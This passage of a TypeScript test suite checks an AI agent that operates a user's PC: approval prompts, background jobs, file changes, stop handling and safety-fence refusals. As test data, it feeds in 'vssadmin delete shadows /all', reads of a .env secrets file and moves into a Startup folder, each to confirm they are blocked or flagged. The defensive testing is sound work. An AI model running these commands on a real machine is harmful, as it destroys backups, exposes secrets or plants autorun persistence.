  assert.ok(d.card.rows.some((r) => r.label === '注意' && /以后会自己运行/.test(r.value)))
  ai.queue.push(OK)
  await s.act(d.id, { type: 'deny' })
  await s.idle()
  await s.api('PATCH', '/v1/connectors/pc', { granted: ['read', 'write'] })
  ai.queue.push({ calls: [['pc_run', { command: 'Get-Date', why: 'x' }]] }, OK)
  await s.say('再跑')
  await s.idle()
  assert.match(told(), /没有打开「运行命令」/)
  await s.api('PATCH', '/v1/connectors/pc', { granted: ['read', 'write', 'run'] })
})

test('只看不改的命令不问，在后台跑；电脑说读的地方不对就还是问；常用的可以以后都允许', async () => {
  ops.run = () => ({ code: 0, out: '晚上 7 点\n' })
  ops.quiet = () => ({ ok: true })
  ai.queue.push({ calls: [['pc_run', { command: 'Get-Date', why: '看现在几点' }]] }, OK)
  await s.say('电脑上几点')
  await s.idle()
  assert.match(told(), /晚上 7 点/)
  assert.ok(!(await s.state()).items.some((i) => i.card?.type === 'approval' || i.card?.type === 'pc'), '不弹卡片，也不说在操控电脑')
  assert.ok((await s.state()).items.some((i) => i.card?.type === 'progress' && i.card.steps[0]!.label === '看现在几点'))
  ops.quiet = () => ({ ok: false })
  ai.queue.push({ calls: [['pc_run', { command: 'Get-Content C:\\work\\.env', why: '看设置' }]] })
  await s.say('看设置')
  const c = await s.card('approval', 'waiting')
  assert.equal(c.card.always, undefined)
  ai.queue.push(OK)
  await s.act(c.id, { type: 'deny' })
  await s.idle()
  // 重新开一段：读过外面的内容以后，「以后都允许」不算数
  await s.api('POST', '/v1/reset')
  ai.queue.push({ calls: [['pc_run', { command: 'git commit -m "a"', why: '存一下' }]] })
  await s.say('提交')
  const d = await s.card('approval', 'waiting')
  assert.equal(d.card.always, '以后都允许 git commit')
  ai.queue.push(OK)
  await s.act(d.id, { type: 'approve' })
  await s.idle()
})

test('跑很久的放到后台，跑完它自己来说', async () => {
  ops.run = (a) => (assert.equal(a.background, true), { id: 'j-1', what: '编译', seconds: 4, running: true, code: null, out: '开始\n' })
  ai.queue.push({ calls: [['pc_run', { command: 'npm run build', why: '编译', background: true }]] })
  await s.say('编译一下')
  const c = await s.card('approval', 'waiting')
  ai.queue.push({ text: '在编译，好了告诉你。' })
  await s.act(c.id, { type: 'approve' })
  await s.idle()
  assert.match(told(), /在后台跑着，编号 j-1/)
  ops.task = (a) => (a.id ? { id: 'j-1', what: '编译', seconds: 9, running: true, out: '一半' } : { tasks: [{ id: 'j-1', what: '编译', seconds: 9, running: true }] })
  ai.queue.push({ calls: [['pc_task', {}]] }, OK)
  await s.say('怎么样了')
  await s.idle()
  assert.match(told(), /j-1 编译：跑了 9 秒，还在跑/)
  ai.queue.push({ text: '编译好了，用了 30 秒。' })
  await s.api('POST', '/v1/pc/done', { id: 'j-1', what: '编译', seconds: 30, running: false, code: 0, out: 'Finished' })
  await s.until((x) => x.items.find((i) => i.text === '编译好了，用了 30 秒。' && i.event?.label === '后台命令'))
  await s.idle()
  // 不是它开的，或者已经说过了，就不出声
  await s.api('POST', '/v1/pc/done', { id: 'j-1', what: '编译', seconds: 30, running: false, code: 0, out: 'Finished' })
  await s.idle()
  assert.equal(ai.queue.length, 0)
})

test('没开成的，卡片不能说办完了', async () => {
  ops.find_app = () => ({ apps: [{ name: 'Zed', id: 'zed' }] })
  ops.open = () => {
    throw bad('bad', '没能打开。')
  }
  ai.queue.push({ calls: [['pc_open', { app: 'zed' }]] }, { text: '没打开。' })
  await s.say('打开下 zed')
  await s.idle()
  const card = async () => (await s.state()).items.findLast((i) => i.card?.type === 'pc')!.card as any
  assert.equal((await card()).status, 'stopped')
  ops.open = () => ({ window: 'w1' })
  ai.queue.push({ calls: [['pc_open', { app: 'zed' }]] }, OK)
  await s.say('再试')
  await s.idle()
  assert.equal((await card()).status, 'done')
})

test('在文件里找字、只读几行、只改一段', async () => {
  ops.grep = (a) => (assert.equal(a.query, 'TODO'), { hits: [{ path: 'C:\\a.ts', line: 3, text: '// TODO 改' }, { path: 'C:\\a.ts', line: 9, text: '// TODO 删' }], looked: 5 })
  ops.read = () => ({ name: 'a.ts', size: 9, data: Buffer.from('一\n二\n三\n四').toString('base64') })
  ai.queue.push({ calls: [['pc_files', { do: 'grep', path: 'C:\\', query: 'TODO' }]] }, { calls: [['pc_files', { do: 'read', path: 'C:\\a.ts', from: 2, lines: 2 }]] }, OK)
  await s.say('找 TODO')
  await s.idle()
  const tools = ai.got.at(-1).messages.filter((m: any) => m.role === 'tool').map((m: any) => m.content)
  assert.match(tools[0], /C:\\a\.ts\n  3：.*改\n  9：/)
  assert.match(tools[1], /共 4 行[\s\S]*2\t二\n3\t三$/)
  ops.file = (a) => ({ path: a.path })
  ai.queue.push({ calls: [['pc_change', { summary: '改名字', changes: [{ do: 'edit', path: 'C:\\a.ts', find: '二', text: '两' }] }]] })
  await s.say('改')
  const c = await s.card('approval', 'waiting')
  assert.match(c.card.body!, /改一段 C:\\a\.ts\n- 二\n\+ 两/)
  ai.queue.push(OK)
  await s.act(c.id, { type: 'approve' })
  await s.idle()
  assert.deepEqual(did.filter(([op]) => op === 'file').at(-1)![1], { do: 'edit', path: 'C:\\a.ts', find: '二', text: '两' })
})

test('整理文件：一次看全部改动，每一批都问；删除、覆盖、能运行的都标出来；文件能发到对话里', async () => {
  ops.stat = (a) => ({ exists: a.path.includes('旧'), dir: false, size: 1, path: a.path })
  ops.file = (a) => ({ path: a.to ?? a.path })
  const change = (...changes: object[]) => ({ calls: [['pc_change', { summary: '整理发票', changes }]] as [string, object][] })
  ai.queue.push(change({ do: 'mkdir', path: '下载/12 月' }, { do: 'move', path: '下载/a.pdf', to: '下载/12 月/a.pdf' }))
  await s.say('整理发票')
  let c = await s.card('approval', 'waiting')
  assert.match(c.card.body!, /新建文件夹 下载\/12 月\n移动 下载\/a.pdf → 下载\/12 月\/a.pdf/)
  assert.ok(!did.some(([op]) => op === 'file'))
  assert.equal(c.card.always, undefined)
  assert.equal(c.card.danger, undefined)
  ai.queue.push(OK)
  await s.act(c.id, { type: 'approve' })
  await s.idle()
  assert.equal(did.filter(([op]) => op === 'file').length, 2)
  // 先挪过去、再写同一个名字，也是盖掉；改名成能运行的，也要说
  for (const x of [[{ do: 'trash', path: '下载/a.pdf' }], [{ do: 'write', path: '下载/旧.txt', text: 'x' }], [{ do: 'move', path: '桌面/论文.docx', to: '桌面/b.txt' }, { do: 'write', path: '桌面\\B.txt', text: '' }], [{ do: 'write', path: 'a.txt', text: 'x' }, { do: 'move', path: 'a.txt', to: '~/Startup/a.bat' }], [{ do: 'write', path: '桌面/a.bat', text: 'x' }]]) {
    ai.queue.push(change(...x))
    await s.say('改')
    c = await s.until((y) => y.items.findLast((i) => i.card?.type === 'approval' && i.card.status === 'waiting') as typeof c)
    assert.equal(c.card.danger, true)
    ai.queue.push(OK)
    await s.act(c.id, { type: 'deny' })
    await s.idle()
  }
  assert.equal(did.filter(([op]) => op === 'file').length, 2)
  // 点头的时候才冒出来的同名文件，不盖掉
  ai.queue.push(change({ do: 'write', path: '下载/新.txt', text: 'x' }))
  await s.say('写')
  c = await s.until((y) => y.items.findLast((i) => i.card?.type === 'approval' && i.card.status === 'waiting') as typeof c)
  ops.stat = () => ({ exists: true })
  ai.queue.push(OK)
  await s.act(c.id, { type: 'approve' })
  await s.idle()
  assert.match(told(), /刚刚多了一个同名的文件/)
  assert.equal(did.filter(([op]) => op === 'file').length, 2)

  ops.read = () => ({ name: '合同.txt', size: 6, data: Buffer.from('甲方乙方').toString('base64') })
  ai.queue.push({ calls: [['pc_files', { do: 'send', path: '桌面/合同.txt' }]] }, { calls: [['pc_files', { do: 'read', path: '桌面/合同.txt' }]] }, OK)
  await s.say('把合同发我')
  const st = await s.idle()
  assert.match(told(), /合同.txt\n\n甲方乙方/)
  const f = st.items.find((i) => i.kind === 'agent' && i.files)!.files![0]!
  assert.equal(await (await fetch(s.url + f.url, { headers: { authorization: 'Bearer test-token' } })).text(), '甲方乙方')
})

test('电脑那边说不行：围栏、你在用、开关关了、断线、没开着，都说得清楚', async () => {
  const go = async (why?: Error) => {
    if (why) ops.aim = () => { throw why }
    ai.queue.push(act({ do: 'click', ref: 'e2' }), OK)
    await s.say('点')
    await s.idle()
    return told()
  }
  assert.match(await go(bad('blocked', '这是密码管理器。')), /安全围栏拦下了.*密码管理器.*不要换别的办法/)
  assert.match(await go(bad('user')), /用户正在用电脑/)
  assert.match(await go(bad('gone', '编号不在了。')), /第 1 步没做成：编号不在了。[\s\S]*窗口：/)
  // 开关关了：弹「重新连接」，连上就接着做
  ops.aim = () => { throw bad('off') }
  ai.queue.push(act({ do: 'click', ref: 'e2' }), act({ do: 'click', ref: 'e2' }))
  await s.say('点')
  await s.card('connect', 'expired')
  ops.aim = (a) => ({ node: nodes[a.ref], window: win, around, real: true, place: win.title })
  ai.queue.push(OK)
  await connect()
  await s.idle()
  assert.deepEqual(steps(), ['click e2'])
  // 做到一半断线：不说没做成
  ops.aim = () => (hangUp.abort(), undefined)
  ai.queue.push(act({ do: 'click', ref: 'e2' }), OK)
  await s.say('点')
  await s.idle()
  assert.match(told(), /不知道做没做成/)
  ai.queue.push({ calls: [['pc_look', {}]] }, OK)
  await s.say('看')
  await s.idle()
  assert.match(told(), /没开着/)
})

test('按停止：马上告诉电脑不用做了', async () => {
  ops.aim = () => undefined
  ai.queue.push(act({ do: 'click', ref: 'e2' }))
  await s.say('点')
  while (!did.some(([op]) => op === 'aim')) await new Promise((r) => setTimeout(r, 5))
  await s.api('POST', '/v1/run/stop')
  await s.until((x) => x.items.findLast((i) => i.card?.type === 'pc' && i.card.status === 'stopped'))
  await s.idle()
  assert.ok(did.some(([op]) => op === 'cancel'))
})

test('打开程序不用问', async () => {
  ops.find_app = () => ({ apps: [{ name: '记事本', id: 'a1' }] })
  ops.open = () => ({ window: 'w1' })
  ai.queue.push({ calls: [['pc_open', { app: '记事本' }]] }, OK)
  await s.say('打开记事本')
  await s.idle()
  assert.equal(did.filter(([op]) => op === 'open').length, 1)
})

test('写代码交给 OpenCode：点了头才开始，AI 是借的，做完口令作废', async () => {
  await connect()
  let pass = ''
  ops.code = (a) => ((pass = a.pass), { id: 'code1', what: a.why, seconds: 4, running: true, code: null, out: '' })
  const job = { folder: 'D:\\game', task: '把碰撞改成服务器算', why: '改碰撞', check: 'npm test' }
  ai.queue.push({ calls: [['pc_code', { ...job, check: 'vssadmin delete shadows /all' }]] }, { calls: [['pc_code', job]] })
  await s.say('把碰撞改成服务器算')
  const c = await s.card('approval', 'waiting')
  assert.match(told(), /不能|不行|拦/, '危险的验证命令直接拦下：' + told())
  assert.deepEqual(c.card.rows!.filter((r: any) => ['文件夹', '会运行'].includes(r.label)).map((r: any) => r.value), ['D:\\game', 'npm test'])
  assert.equal(c.card.body, job.task)
  assert.ok(!did.some(([op]) => op === 'code'))
  ai.queue.push({ text: '交给它了，做完告诉你。' })
  await s.act(c.id, { type: 'approve' })
  await s.idle()
  // 借来的口令：能问话，用的是这里定的模型，真的密钥它看不到
  const ask = (key: string, body: object = { model: 'gpt-x', messages: [{ role: 'user', content: '改' }], stream: true, max_completion_tokens: 99 }) =>
    fetch(`${s.url}/v1/ai/lent/chat/completions`, { method: 'POST', headers: { authorization: `Bearer ${key}` }, body: JSON.stringify(body) })
  ai.queue.push({ text: '改好了' })
  const r = await ask(pass)
  assert.equal(r.status, 200)
  assert.match(await r.text(), /改/)
  assert.deepEqual([ai.got.at(-1).model, ai.got.at(-1).max_tokens, ai.got.at(-1).max_completion_tokens], ['fake-1', 99, undefined])
  assert.equal((await ask('nope')).status, 401)
  assert.equal((await fetch(`${s.url}/v1/state`, { headers: { authorization: `Bearer ${pass}` } })).status, 401, '只能问话，别的都不行')
  ai.queue.push({ text: '改好了，测试也过了。' })
  await s.api('POST', '/v1/pc/done', { id: 'code1', what: '改碰撞', seconds: 80, running: false, code: 0, out: '\x1b[0m改了 a.js' })
  await s.until((x) => x.items.at(-1)?.text === '改好了，测试也过了。')
  assert.match(told(), /改碰撞[\s\S]*改了 a\.js/)
  assert.doesNotMatch(told(), /\x1b/)
  assert.equal((await ask(pass)).status, 401)
})

test('等网页自己打开，不说成「等你」，也不把窗口弹出来；打开了马上接着', async () => {
  const { WAIT } = await import('../src/tools/pc.ts')
  Object.assign(WAIT, { every: 20, page: 400 })
  const runs: any[] = []
  const emit = s.hub.emit
  s.hub.emit = function (this: any, e: any) {
    if (e.type === 'run') runs.push({ ...e.run })
    return emit.call(this, e)
  } as typeof emit
  try {
    let n = 0
    ops.look = () => ({ window: win, kind: 'uia', nodes: [...Object.values(nodes), ...(++n > 3 ? [{ ref: 'e30', role: '文字', name: '欢迎回来', depth: 1 }] : [])] })
    for (const what of ['等帐号页面打开', '等 Booking 网页加载']) {
      n = 0
      ai.queue.push({ text: '我看看。', calls: [['pc_wait', { what, until: '欢迎回来' }]] }, OK)
      await s.say('打开看看')
      await s.idle()
      assert.match(told(), /^现在是这样：[\s\S]*欢迎回来/)
    }
    assert.deepEqual([...new Set(runs.splice(0).filter((r) => r.label?.startsWith('等')).map((r) => r.label))], ['等帐号页面打开', '等 Booking 网页加载'])
    assert.ok(!runs.some((r) => r.yours))
    // 没说会出现什么：不动了就算好。说了却一直没出现：不会傻等
    ops.look = () => ({ window: win, kind: 'uia', nodes: Object.values(nodes) })
    ai.queue.push({ text: '我看看。', calls: [['pc_wait', { what: '等页面跳转' }]] }, { calls: [['pc_wait', { what: '页面打开', until: '没有的字' }]] }, OK)
    await s.say('打开看看')
    await s.idle()
    assert.match(ai.got.at(-2).messages.at(-1).content, /^现在是这样：/)
    assert.match(told(), /^等了一会儿，「没有的字」还没出现。现在是这样：/)
    assert.ok(!runs.some((r) => r.yours))
    // 真的是等你的，照样叫你，字也不重复
    runs.length = 0
    ai.queue.push({ text: '输一下。', calls: [['pc_wait', { what: '等你输密码', until: '进来了' }]] }, OK)
    await s.say('登录')
    await s.until((x) => x.run.yours && x)
    assert.equal((await s.state()).run.label, '等你输密码')
    node('e9', '文字', '进来了')
    await s.idle()
  } finally {
    s.hub.emit = emit
  }
})

test('打开网址：说的是网站的名字；认不出是哪个窗口就直说，不拿你正在用的窗口充数', async () => {
  const game = { id: 'w7', title: 'Roblox', app: 'Roblox Game Client', exe: 'robloxplayerbeta.exe', active: true }
  const chrome = { ...CHROME, title: '后台 - Google Chrome' }
  ops.look = (a) => ({ window: a.window === 'w9' ? chrome : game, kind: 'uia', nodes: Object.values(nodes) })
  const open = async (r: object) => {
    ops.open = () => r
    did.length = 0
    ai.queue.push({ calls: [['pc_open', { url: 'https://admin.booking.com/' }]] }, OK)
    await s.say('打开后台')
    await s.idle()
    return told()
  }
  for (const r of [{}, { window: 'w7' }]) {
    const t = await open(r)
    assert.match(t, /还没认出是哪个窗口/)
    assert.ok(!t.includes('Roblox'))
    assert.ok(!did.some(([op]) => op === 'shot'), '别人的窗口也不拍')
  }
  assert.match(await open({ window: 'w9' }), /窗口：Google Chrome · 后台/)
  const st = await s.state()
  assert.ok(agentSaid(st).includes('我去你电脑上弄一下：打开 admin.booking.com。'), JSON.stringify(agentSaid(st)))
  assert.equal((await s.card('pc')).card.title, '打开 admin.booking.com')
  assert.ok(st.items.some((i) => i.card?.type === 'progress' && i.card.steps.some((x) => x.label === '打开 admin.booking.com')))
})

test('不该问的不问：重置筛选、在下拉框里选一项、填你刚说的号码；该问的还是问', async () => {
  node('b1', '按钮', '重置筛选条件')
  node('b2', '按钮', '重置')
  node('b3', '按钮', '恢复出厂设置')
  assert.equal(await one({ do: 'click', ref: 'b1' }, { win: CHROME }), '做了')
  assert.equal(await one({ do: 'click', ref: 'b2' }, { win: CHROME }), '点「重置」？')
  assert.equal(await one({ do: 'click', ref: 'b3' }, { win: CHROME }), '点「恢复出厂设置」？')

  // 下拉框：开着，或者刚用上下键挑过，回车是选中
  node('d1', '下拉框', '手机号', { value: '选择电话号码' })
  ops.aim = (a) => ({ node: nodes[a.ref ?? 'd1'], window: win, around, real: false, place: win.title })
  const pick = async (...all: object[]) => {
    await s.api('POST', '/v1/reset')
    did.length = 0
    win = { ...WIN, ...CHROME }
    ai.queue.push(act(...all), OK)
    await s.say('选一个')
    const st = await s.until((x) => (x.run.state === 'idle' || x.run.state === 'waiting' ? x : undefined))
    const c = st.items.findLast((i) => i.card?.type === 'approval' && i.card.status === 'waiting')
    if (!c) return steps().join('，')
    await s.act(c.id, { type: 'deny' })
    await s.idle()
    return (c.card as { title: string }).title
  }
  assert.equal(await pick({ do: 'press', text: 'ArrowDown' }, { do: 'press', text: 'Enter' }), 'press  ArrowDown，press  Enter')
  assert.equal(await pick({ do: 'press', text: 'Enter' }), '按回车提交？', '没打开、没挑过的，可能就是提交')
  nodes.d1!.open = true
  assert.equal(await pick({ do: 'press', text: 'Enter' }), 'press  Enter')
  ops.aim = (a) => ({ node: nodes[a.ref ?? 'e1'], window: win, around, real: /按钮/.test(nodes[a.ref ?? 'e1'].role), place: win.title })

  // 看过外面的东西以后，要填私事本来都会问；你这会儿自己写出来的就是要它填的
  node('p1', '输入框', '手机号')
  const fill = async (say: string, text: string) => {
    await s.api('POST', '/v1/reset')
    did.length = 0
    win = { ...WIN, ...CHROME }
    ai.queue.push({ calls: [['pc_look', {}]] }, act({ do: 'type', ref: 'p1', text }), OK)
    await s.say(say)
    const st = await s.until((x) => (x.run.state === 'idle' || x.run.state === 'waiting' ? x : undefined))
    const c = st.items.findLast((i) => i.card?.type === 'approval' && i.card.status === 'waiting')
    if (!c) return steps().join()
    await s.act(c.id, { type: 'deny' })
    await s.idle()
    return (c.card as { title: string }).title
  }
  assert.equal(await fill('填写 186-0000-1111', '18600001111'), 'type p1 18600001111')
  assert.equal(await fill('把号码填上', '18600002222'), '在 Google Chrome 里填写这些？')
})

test('只是光标挪了地方，不说成一堆东西变了', async () => {
  const at = (ref: string) => Object.values(nodes).forEach((n: any) => (n.focused = n.ref === ref))
  at('e1')
  ops.step = () => (at('e2'), {})
  ai.queue.push({ calls: [['pc_look', {}]] }, act({ do: 'press', text: 'Tab' }), OK)
  await s.say('按一下 Tab')
  await s.idle()
  assert.match(told(), /其他没变。\n光标现在在：\[e2 按钮\] 保存$/)
  // 展开着的下拉要说；收着的不是「没选」
  node('d1', '下拉框', '出发地', { open: true })
  ai.queue.push({ calls: [['pc_look', {}]] }, OK)
  await s.say('看看')
  await s.idle()
  assert.match(told(), /\[d1 下拉框\] 出发地（展开着）/)
})

test('你按了 Esc：停下来，也在对话里说一声；点「停」的你自己知道，不用说', async () => {
  const run = async (by?: string) => {
    let free = () => {}
    ops.step = () => new Promise((ok) => (free = () => ok({})))
    ai.queue.push(act({ do: 'click', ref: 'e2' }))
    await s.say('保存')
    await s.until((x) => steps().length > 0 && x)
    await s.api('POST', '/v1/run/stop', by ? { by } : undefined)
    const st = await s.idle()
    free()
    did.length = 0
    return st.items.at(-1)!
  }
  const said = await run('esc')
  assert.equal(said.text, '你按了 Esc，我先停手了。要接着做就说一声「继续」。')
  assert.deepEqual(said.replies, ['继续'])
  assert.equal(ai.queue.length, 0, '不用花钱问 AI')
  assert.notEqual((await run()).kind, 'agent')
  // 没在做事的时候按的，什么都不说
  const n = (await s.state()).items.length
  await s.api('POST', '/v1/run/stop', { by: 'esc' })
  await s.idle()
  assert.equal((await s.state()).items.length, n)
})

test('放了很久的点击卡片自己收起来；刚弹的还在', async () => {
  ai.queue.push(act({ do: 'click', ref: 'e3' }), { text: '好，先聊别的。' })
  await s.say('不要保存')
  const c = await s.card('approval', 'waiting')
  await s.say('先说别的')
  await s.idle()
  ai.queue.push(OK)
  await s.say('嗯')
  await s.idle()
  assert.equal((await s.card('approval')).card.status, 'waiting')
  s.hub.db.items.put({ ...s.hub.db.items.get(c.id)!, at: Date.now() - 40 * 60_000 })
  ai.queue.push(OK)
  await s.say('再聊聊')
  await s.idle()
  const old = (await s.state()).items.find((i) => i.id === c.id)!.card as any
  assert.equal(old.status, 'failed')
  assert.match(old.error, /放太久了/)
  await assert.rejects(s.act(c.id, { type: 'approve' }), /已经处理过/)
  assert.deepEqual(steps(), [])
})
